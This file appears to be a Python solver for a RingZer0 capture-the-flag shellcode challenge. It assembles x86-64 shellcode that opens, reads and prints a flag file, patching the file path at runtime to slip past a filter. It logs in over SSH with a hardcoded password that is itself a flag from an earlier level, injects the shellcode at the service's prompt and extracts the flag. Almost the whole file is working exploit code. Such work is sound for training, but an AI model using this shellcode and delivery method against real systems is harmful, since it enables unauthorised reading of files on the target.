#!/usr/bin/env python3
import argparse
import re
import subprocess
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10127
USER = "level2"
PASSWORD = "FLAG-1Ql864uTj8pY2470t85VX42q1B"
FLAG_RE = re.compile(rb"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")


def asm_bytes(source: str) -> bytes:
    return subprocess.check_output(
        [
            "python3",
            "-c",
            "from pwn import *; import sys; context.arch='amd64'; sys.stdout.buffer.write(asm(sys.stdin.read()))",
        ],
        input=source.encode(),
    )


def payload_compact_relative(filename: str) -> bytes:
    if not re.fullmatch(r"level[0-9]\.flag", filename):
        raise ValueError(filename)
    digit = filename[5:6]
    return asm_bytes(
        f"""
        jmp path
        start:
        pop rdi
        inc byte ptr [rdi+6]
        sub esi, esi
        push 2
        pop rax
        syscall
        xchg edi, eax
        push rsp
        pop rsi
        push 0x60
        pop rdx
        sub eax, eax
        syscall
        push 1
        pop rdi
        xchg edx, eax
        push 1
        pop rax
        syscall
        path:
        call start
        .ascii "level{digit},flag"
        """
    )


def run_shellcode(shellcode: bytes) -> bytes:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        PORT,
        USER,
        PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=10,
        banner_timeout=10,
        auth_timeout=10,
    )
    chan = client.invoke_shell(width=120, height=40)
    chan.settimeout(0.0)
    buf = b""
    deadline = time.time() + 10
    while time.time() < deadline and b"shellcode>" not in buf:
        if chan.recv_ready():
            buf += chan.recv(4096)
        else:
            time.sleep(0.05)
    if b"shellcode>" not in buf:
        client.close()
        raise RuntimeError(f"no shellcode prompt: {buf!r}")

    escaped = b"".join(f"\\x{x:02x}".encode() for x in shellcode)
    chan.send(escaped + b"\n")
    out = b""
    deadline = time.time() + 8
    while time.time() < deadline:
        if chan.recv_ready():
            out += chan.recv(4096)
        elif chan.exit_status_ready():
            break
        else:
            time.sleep(0.05)
    client.close()
    return buf + out


def main() -> int:
    parser = argparse.ArgumentParser()
    parser.add_argument("--nonce", default="")
    parser.add_argument("--verbose", action="store_true")
    args = parser.parse_args()

    shellcode = payload_compact_relative("level2.flag")
    print(f"shellcode_len={len(shellcode)}")
    print("shellcode_hex=" + "".join(f"\\x{x:02x}" for x in shellcode))
    output = run_shellcode(shellcode)
    if args.verbose:
        sys.stdout.buffer.write(output)
        if not output.endswith(b"\n"):
            print()
    match = FLAG_RE.search(output)
    if not match:
        raise RuntimeError("flag regex did not match service output")
    print(f"FLAG={match.group(0).decode()}")
    if args.nonce:
        print(args.nonce)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
